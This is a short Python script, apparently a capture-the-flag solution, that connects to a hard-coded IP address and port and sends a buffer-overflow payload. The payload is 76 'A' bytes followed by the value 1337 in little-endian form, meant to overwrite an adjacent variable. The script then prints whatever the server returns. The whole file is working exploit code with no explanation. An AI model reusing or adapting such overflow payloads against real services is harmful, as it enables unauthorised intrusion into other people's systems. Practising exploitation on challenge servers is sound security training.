import socket

host, port = "34.100.195.217", 5001
payload = b"A" * 76 + (1337).to_bytes(4, "little") + b"\n"

with socket.create_connection((host, port), timeout=10) as sock:
    sock.settimeout(3)

    try:
        print(sock.recv(4096).decode("latin-1", errors="replace"), end="")
    except TimeoutError:
        pass

    sock.sendall(payload)

    while True:
        try:
            data = sock.recv(4096)
        except TimeoutError:
            break
        if not data:
            break
        print(data.decode("latin-1", errors="replace"), end="")